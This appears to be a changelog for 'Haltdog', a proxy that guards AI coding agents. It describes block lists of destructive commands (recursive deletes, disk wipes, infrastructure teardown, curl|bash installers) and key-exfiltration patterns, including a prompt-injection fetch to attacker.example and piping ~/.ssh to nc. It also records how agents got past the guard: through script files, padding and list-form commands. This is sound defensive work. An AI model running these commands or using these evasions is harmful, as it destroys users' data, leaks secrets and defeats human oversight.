- The PyPI page links to the website, source, issues, changelog and security policy (`[project.urls]`).
- The credential alert (X01) names the key in words ("Sent a GitHub token to the model") instead of an internal
  label ("github_token").
- Settings and agent limits are checked: a non-number was a 500 error, and a negative, zero or NaN value was
  saved, which could switch a rule off without a word (a NaN budget) or stop every call (identical calls in a
  row = 0). Each number now has a range and a bad one is refused with a reason; alert and dashboard addresses
  must be http(s). The dashboard shows why any action failed instead of doing nothing. The same ranges apply to
  `haltdog.yaml` and `HALTDOG_*` (a bad one stops `haltdog run` with one line saying which; `haltdog doctor`
  shows it too), and a bad value saved by 0.1.0 is skipped with a warning, keeping the default.
- A task whose calls were refused before sending (personal ID, paused agent or project, spent budget) no longer
  reads “No problems found”. Long agent sheets scroll instead of squeezing their rows, and saving one keeps
  `disabled_rules` set through the API.
- An odd request body (a message that is a bare string, a model that is a number, tools that are not a list)
  made the pre-check fail, so that call skipped the gate (pause, budgets, personal IDs) and left a traceback
  in the log. Every body is now read as far as it makes sense and the gate always runs. Found by sending
  thousands of malformed bodies at all five protocols.
- **The dangerous-command guard could hang the proxy.** Several of its patterns were quadratic or cubic on a long
  tool call that repeats a command word: `git push -f` repeated took minutes, `Remove-Item -Recurse` about
  2.5 minutes, `dd` 11 seconds, `curl` 4 seconds, all on the event loop, so every agent waited. Rewritten to read
  each shell segment once (git push and git clean token by token); the worst of 46 hostile 60,000-character
  inputs now takes 0.2 s, and a test keeps it so. `git clean -dfx` (flags in that order) was also missed before.
- **More irreversible commands are blocked** (X04): `terraform destroy -auto-approve` and `apply -destroy`,
  `kubectl delete namespace`, `delete all --all` and volume claims, `aws s3 rm --recursive`, `aws s3 rb --force`,
  RDS, DynamoDB and EC2 deletes, `gcloud projects delete`, `docker system prune --volumes`, `heroku pg:reset`,
  `fly apps destroy`, `prisma migrate reset`, `rails db:drop`, `dropdb`, `supabase db reset --linked`,
  `DELETE ... WHERE 1=1`, force pushes as `+main` and deletes of protected branches (`:main`, `--delete`),
  `find ~ -exec rm`, `chown -R ... /`, `${HOME}` targets, paths that climb to a home or root folder (`~/..`,
  `/usr/local/../..`), Windows `del /s C:\*` and `Format-Volume`, and `bash <(curl ...)` or
  `sh -c "$(curl ...)"`. Everyday forms stay allowed (a single S3 object, one pod,
  `terraform plan -destroy`, local `supabase db reset`, `WHERE 1=1 AND ...`).
- **Windows deletes are read like `rm -rf`** (X04): `Remove-Item -Recurse` (and `ri`, `rm`, `del` with `-r`,
  `-Path`, `-LiteralPath`), `rd /s`, `rmdir /s` and `del /s` on a drive root, `C:\Windows`, `C:\Users`, a user's
  home, `Program Files`, `~`, `$HOME`, `$env:USERPROFILE` or `%USERPROFILE%`; `Get-ChildItem C:\ -Recurse |
  Remove-Item`; and the same inside `cmd /c "..."` or `powershell -c "..."`. Only `Remove-Item -Recurse -Force C:\`
  in one fixed word order was caught before. PowerShell installers that run what they download are caught too:
  `irm ... | iex`, `iex (irm ...)`, `Invoke-Expression (New-Object Net.WebClient).DownloadString(...)`,
  `[scriptblock]::Create((irm ...))`. A project folder (`.\node_modules`, `rd /s /q build`) still passes.
- **Disk wipes are blocked** (X04): `wipefs -a`, `sgdisk --zap-all`, `blkdiscard` on a device, macOS
  `diskutil eraseDisk` / `partitionDisk` / `apfs deleteContainer`, `dd` onto `/dev/rdisk*`, `/dev/mmcblk*` and
  `/dev/vd*`, and `vercel remove --yes`. Fewer false alarms from the same family: `mkfs` that builds an image file
  (`mkfs.ext4 disk.img`), `shred --random-source /dev/urandom file`, `shred -u /tmp/key.pem`, `git rm -r --cached .`
  and `git rm -r .` (git keeps the files) now pass. Checked against all 33,520 example commands in the tldr pages:
  70 are blocked, every one a real wipe or drop. 459 golden cases.
- **More ways to lose data are blocked** (X04): recursive deletes of `/Volumes/<drive>`, WSL's `/mnt/c`, `/Library`,
  `/Applications`, database data folders (`/var/lib/postgresql`, `mysql`, `docker`, ...) and whole personal folders
  (`~/Documents`, `~/Desktop`, `~/Library`, `~/.ssh`), a whole home (`/home/dev`, `/Users/dev`, `~dev`), every dotfile
  (`rm -rf ~/.*`, `rm -rf .*`, also as `.[!.]*` or `.??*`), and the same inside a subshell or with quoted parts (`(rm -rf ~)`, `"${HOME}"/`); `rsync --delete` into `/` or a home folder; `chmod -R` /
  `chown -R` on any system folder (only `/` with mode 777 was caught); `crontab -r`; Mongo `deleteMany({})`, Django
  `objects.all().delete()`, Rails `Model.destroy_all`, Elasticsearch `DELETE /_all`; and the other infrastructure
  tools' destroy-without-asking: `pulumi destroy --yes`, `cdk destroy --force`, `sam delete --no-prompts`,
  `serverless remove`, `az group delete --yes`, `gh repo delete`, `firebase firestore:delete --all-collections`,
  `doctl databases delete --force`, deleting every Docker volume and `docker compose down -v` (the project's
  databases live in its volumes). On Windows: whole personal folders
  (`~\Documents`, `%USERPROFILE%\Desktop`, `$env:APPDATA`), `robocopy /MIR` into a drive or home, `icacls /t` and
  `takeown /r` on `C:\` or `C:\Windows`, deleting shadow copies (`vssadmin delete shadows`, ransomware's first
  step), `bcdedit /delete {current}`, `reg delete HKLM\SOFTWARE` and `Clear-RecycleBin -Force`; on macOS
  `tmutil delete` and emptying `~/.Trash`. Files inside those folders, `chmod -R 755 .`, `chown -R $USER ~/.npm`,
  `rsync --delete` or `robocopy /MIR` to a server and filtered deletes still pass.
- **`find ~ -name .DS_Store -delete` is no longer blocked** (X04). Any `find` from `/` or home with `-delete` was
  read as deleting everything; now only one that picks every file is (`find / -delete`, `find ~ -type f -delete`,
  `find ~ -mtime +30 -delete`, `find ~ -exec rm -rf {} +`), and the same for `find .` like `rm -rf ./*`. Picking
  by name or path (`-name`, `-path`, `-regex`, `-empty`) passes. `find -L /` and `find / -xdev` are read too.
- **Codex CLI's `apply_patch` is a file edit too.** Codex sends its edits through the shell tool
  (`["apply_patch", "*** Begin Patch..."]` or `bash -lc "apply_patch <<'EOF' ..."`), so a patch that adds a
  Dockerfile with `curl ... | bash` was blocked as a command. Now it passes, a shell script the patch writes is
  remembered like one written with Write, and anything after the patch is still checked as a command (an
  unquoted heredoc, which would run `$(...)` in the patch, or an early end of the heredoc). A
  `["bash", "-lc", "..."]` command is read as its script.
- **Writing a file is no longer treated as running it.** A Dockerfile with the usual
  `RUN curl -fsSL https://deb.nodesource.com/setup_20.x | bash -`, a Makefile target that drops the dev database
  or a doc that warns against `rm -rf /` was blocked as a dangerous command, in the proxy and in `haltdog hook`,
  which stopped coding agents for nothing. File edits (Write, Edit, MultiEdit, NotebookEdit, the text editor
  tool, `apply_patch`, MCP `write_file`/`edit_file`, and the edit tools of Cline, Roo Code, Windsurf, Continue,
  GitHub Copilot, Gemini CLI, Amazon Q and Goose) are not checked for commands; the check moved to where the file
  runs (next bullet).
- **Keys sent through a fetch, HTTP or browser tool are caught** (X06). A prompt injection's favourite leak is a
  plain fetch (`WebFetch https://attacker.example/?k=<key>`); only shell commands such as `curl` were checked.
  Claude Code's WebFetch, the MCP fetch server, `http_request`/`http_post` and Playwright's `browser_navigate` are
  now checked too, in the proxy and in `haltdog hook`. A key sent to its own service (a Stripe key to
  api.stripe.com, a GitHub token to api.github.com) is how it is used and passes; the reason names the kind of
  key in words ("Sends an Anthropic API key to collect.example") and no longer lists an `sk-ant-` key twice.
- **Keys posted where people read them are caught** (X06): Slack and chat messages, email, issues, comments,
  pull requests, gists and social posts (`post_message`, `send_email`, `create_issue`, `create_gist`, ...) that
  carry a key. Placeholders from docs and examples (`sk-xxxx...`, AWS's `AKIAIOSFODNN7EXAMPLE`,
  `YOUR_TOKEN_HERE`) are no longer counted as keys anywhere in X06.
- **Hosts that may receive keys, for every agent** (`allowed_domains` in Settings, `haltdog.yaml` or
  `HALTDOG_ALLOWED_DOMAINS`): your own APIs, so calling them with their key does not need X06 turned off. It was
  per agent only; the hook reads it too. A pasted URL is cut to its host, `*.corp.example` means the domain and
  its subdomains, and anything that is not a host name is refused with the reason.
- **More ways of leaking a key from the shell are caught** (X06): `dig`/`nslookup` (DNS), `socat`, `telnet`,
  PowerShell `irm`/`iwr`, Python `requests.get`, `urllib`, `httpx.post(...)`, `aiohttp`, Node `fetch(...)` and `axios(...)`;
  keys read in code (`os.environ["OPENAI_API_KEY"]`, `os.getenv(...)`, `process.env.STRIPE_SECRET_KEY`,
  `$env:...`); every variable at once (`env | curl ...`, `printenv | nc ...`, `json.dumps(os.environ)`,
  `JSON.stringify(process.env)`); a whole `~/.ssh`, `~/.aws` or `~/.gnupg` folder (`tar czf - ~/.ssh | nc ...`);
  and `curl -F file=@.env`; Windows paths too (`$env:USERPROFILE\.aws\credentials`, `%USERPROFILE%\.ssh\id_ed25519`,
  `C:\Users\name\.ssh`). `.env.example` and friends, public keys (`id_rsa.pub`) and pages such as
  `.netrc-format.html` are not secrets. Fixed: docker's `--rm` flag next to a
  `..` path was read as `rm -r`.
- **Login tokens and more upload paths** (X06): a token printed by `gh auth token`, `gcloud auth
  print-access-token`, `aws configure export-credentials`, `az account get-access-token`, `npm config get
  ..._authToken`, or a stored secret from `security find-generic-password`, 1Password `op read`, `vault kv get`,
  `kubectl get secret` or `printenv OPENAI_API_KEY`, sent anywhere but its own service; `~/.git-credentials`,
  GitHub CLI's `hosts.yml`, Claude Code's `.credentials.json`, Azure and Terraform token files and the macOS
  keychain; sent with `ssh`, `aws s3 cp`, `gsutil cp`, `gh gist create`, `openssl s_client`, `smbclient` or `mail`.
  `curl -H "Authorization: Bearer $(gcloud auth print-access-token)" https://...googleapis.com` (how Vertex AI is
  called) still passes. **Fixed a false alarm:** a key file used to log in (`scp -i ~/.ssh/id_ed25519 build.tar
  host:`, `rsync -e "ssh -i ..."`, `-o IdentityFile=...`, `--key-file`) was blocked as sending the key.
- **Calling an API with its own key is no longer a leak** (X06). `curl https://api.stripe.com/... -u
  $STRIPE_SECRET_KEY:`, `$SLACK_BOT_TOKEN` to slack.com, `$VERCEL_TOKEN` to api.vercel.com and about 50 other
  services were blocked as sending a secret variable; the variable's name now says whose key it is (exact domains,
  so `stripe.evil.example` is not Stripe). A host that any customer can own (`acme.supabase.co`,
  `acme.atlassian.net`, an Azure resource, an API Gateway or Lambda URL) is not the service itself: put yours in
  **Hosts that may receive keys** (a blocked call's details, and `haltdog hook`'s answer to the agent, now say so). Loading a file into the environment (`source .env`, `--env-file .env`) is not
  sending it. The server of an `scp`, `rsync`, `sftp` or `ssh` command is read, so the reason names it
  ("Sends a credentials file to web") and your own servers can go in **Hosts that may receive keys**.
- **Downloads are not uploads** (X06). Only the sources of a copy leave the machine, and only to a remote
  destination: `aws s3 cp s3://cfg/prod/.env .env`, `scp web:/srv/app/.env .` and `rsync --exclude .env ./ web:/srv/`
  were blocked as sending a credentials file, and so was `ssh web 'cat /srv/app/.env'`, which reads the server's own
  file. What the local shell feeds in (`ssh host 'cat > k' < ~/.ssh/id_rsa`, `aws s3 cp - s3://b/k < .env`) and a
  command run by `-e` or `ProxyCommand` still count, and only a real copy command is read this way (`nc host 1 ssh
  < .env` is nc). An upload names its bucket ("Sends a credentials file to s3://acme-config"), and your own bucket can go in
  **Hosts that may receive keys** by its exact name.
- A very long command (over 20,000 characters) was only partly read by some checks, so padding could push a
  Windows wipe (`robocopy /MIR`), a script run or a credentials upload out of sight. All of it is read now.
- **`git add .env` is caught** (X06): adding `.env`, `.env.production`, a private key or another credentials file
  to git, where the next push would publish it (the classic leaked-key incident). `.env.example` and `git add -A`
  pass.
- **Running a script runs its lines.** Writing a blocked command into a file and running the file got around the
  guard. A command that runs a shell script (`bash teardown.sh`, `./teardown.sh`, `cd infra && ./down.sh`,
  `source env.sh`, `pwsh -File x.ps1`) is now checked against the script: `haltdog hook` reads it from disk
  (shell scripts up to 256 KB; comment lines skipped), the proxy remembers shell scripts the agent wrote or edited
  earlier in the same task. The reason names the script: "Runs `./teardown.sh`, a script with a dangerous line
  (destroys infrastructure without asking)". Scanned against the 923 shell scripts of a Debian, Node and Python
  install, two were flagged, both for lines the guard blocks as commands too (`git clean -fdx`, `git reset --hard`).
- A secret-looking variable is judged by whole words of its name: `wget "$ARCHIVE_KEYRING_URI"` or
  `$TOKENIZER_PATH` no longer counts as sending a secret (`$OPENAI_API_KEY`, `$GITHUB_TOKEN` still do).
- A command given as a list, as exec, subprocess and container tools take it (`{"command": ["rm", "-rf", "/"]}`,
  `argv`, `args`, or several `commands`), was not checked for danger at all, in the proxy or in `haltdog hook`.
  It is now read as the command it runs.
- An odd reply from a provider or a gateway in front of it (a tool name that is a number, arguments that are an
  object, a token count that is text, a list where an object belongs) made the rule check fail, so that call
  was not metered or not stored, and the tool guard was off for the rest of that stream. Replies are now read
  defensively too. Checked with 1,200 odd replies and streams across five protocols: every byte reached the
  agent unchanged, every call was recorded, no errors.
- A call whose text held half of an emoji (a lone `\ud83d` JSON escape, which models sometimes produce) was
  not recorded at all, because no database accepts such text. The half is now stored as “?”; what is sent
  and returned is never changed (when Haltdog adds `include_usage` to an OpenAI stream, the half stays escaped).
- Accessibility: an automated check (axe-core 4.14) of all 12 dashboard pages in light and dark mode now finds
  nothing. Fixed: grey status text and the version line were too faint, links inside sentences were told apart
  by colour alone in dark mode (now underlined), the Projects table had an unnamed column, and a task whose
  first message was only spaces had an empty link (now named by its ID; such titles are no longer stored).
- Typing in the Tasks search box lost the cursor whenever a live update redrew the page (a busy agent sends
  several a second). Any box on a page keeps its focus and caret through live updates now.
- The Agents page asked the database once per agent; with 400 agents each refresh took about half a second.
  It is one query now (about 20 ms), and so is the start-up read of today's spend per agent.
- Pausing, resuming or setting rules for an agent name that has never connected answered “ok” but changed
  nothing that lasted (a typo in a script looked like it worked). It is now a 404 that says so.
- `haltdog doctor` reads the settings saved on the dashboard (mode, Telegram, webhook), so it no longer says
  “no alert channel” when alerts were set up on the Alerts page, and it warns when all agents are paused.
- Your own model prices: `pricing:` in `haltdog.yaml` was documented but never read, so OpenAI, Gemini and other
  models stayed on the fallback price, marked estimated. It now works (model-name prefix -> `input`, `output`,
  optional `cache_read`, `cache_write`, `offpeak_factor`), also as `HALTDOG_PRICING` JSON; see the example config.
  `HALTDOG_PROJECT_BUDGETS` is read as JSON too.
- An OpenAI Responses API reply (non-streaming) was recorded as an error, because every such reply carries
  `"error": null`; the same for any OpenAI or Gemini body with an empty error field. OpenTelemetry spans of
  those calls were marked failed.
- `haltdog demo` crashed on Windows consoles that are not UTF-8 (cp1252).
- `POST /api/v1/demo/start` with no body returned 422.
- Several rule and masking patterns could take seconds to minutes on hostile tool output (ReDoS); all are
  linear now, and a large SSE event arriving in small chunks no longer slows the stream.
- The smoke test no longer picks up the user's own `HALTDOG_*` settings.
- A support bot answering many customers with the same question was stopped after the third answer (identical
  replies looked like a loop). Calls carrying a per-customer id (`user`, `safety_identifier`, `metadata.user_id`,
  `prompt_cache_key` or an `x-conversation-id` header) are now kept apart, one conversation each.
- “Stopped 3 times within an hour” paused the agent in memory only; it is now saved, so it survives a restart.
- If the dangerous-action guard itself fails, traffic still fails open, but a call that plainly looks
  destructive is held back instead of delivered (proxy and `haltdog hook`). The hook now reads all of its
  input, so a command padded past 5 MB is no longer let through unchecked.
- Parallel calls in one session (for example Claude Code sub-agents) could overwrite each other's step,
  token and cost totals. Totals are now added inside the database, in one transaction with the step and the
  daily meter; this also cuts the writes per call from five to two (about 28% more calls per second).
- A budget stop (agent B01 or project B05) also paused the agent or the task, so it stayed stopped after
  midnight UTC or after a person raised the budget, until someone resumed it by hand. The budget check alone
  holds it now, as the stop message says.
- **Allow once** on a call with two findings (say a recursive delete and a credentials upload) showed only the
  first, and the second then stopped the task again after the call ran. The person now sees every finding
  and one answer covers them all.
- Behind a reverse proxy that rewrites Host, every dashboard change was refused as cross-site. The address in
  `HALTDOG_PUBLIC_URL` now counts as the dashboard's own.
- Call numbers in a task come from the database when written, so they continue after a restart, after a long
  idle time and across parallel callers, and never repeat. Tasks idle for a day leave memory, so a long-running
  proxy (a support bot opens a task per conversation) no longer grows without limit.
- The batch writer never drops a task's or agent's first call, and tasks deleted by Keep task history are
  forgotten in memory too, so a task that comes back is stored again.
- Shutting down while the live demo ran could hang on a database connection.
- On a phone, a long agent id and the projects table made the Agents page wider than the screen, and on a
  320 px screen (iPhone SE, small Android) the top bar and the 7-day chart did on every page.

## 0.1.0 (2026-12-22)

First public release: local proxy for Anthropic, OpenAI, Gemini, DeepSeek and Ollama; loop, token-burn,
chatter, dangerous-action and fake-completion rules; dashboard; Telegram and webhook alerts; SQLite or
Postgres; Docker image.
